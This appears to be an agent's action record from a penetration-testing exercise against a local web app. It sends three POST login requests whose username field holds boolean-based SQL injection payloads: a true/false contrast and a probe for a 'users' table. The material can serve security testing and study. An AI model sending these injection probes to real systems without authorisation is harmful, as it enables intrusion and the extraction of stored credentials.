# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"bool_true","params":{"form":{"password":"wrongpass123","submit":"submit","username":"admin' AND '1'='1' -- -"},"max-body-size":1024,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"布尔真条件对照","tool_name":"do_http_request"},{"identifier":"bool_false","params":{"form":{"password":"wrongpass123","submit":"submit","username":"admin' AND '1'='2' -- -"},"max-body-size":1024,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"布尔假条件对照","tool_name":"do_http_request"},{"identifier":"probe_users_table","params":{"form":{"password":"wrongpass123","submit":"submit","username":"admin' AND (SELECT COUNT(*) FROM users)=1 -- -"},"max-body-size":1024,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"探测 users 表存在与行数","tool_name":"do_http_request"}],"identifier":"sqli_bool_contrast"}
```

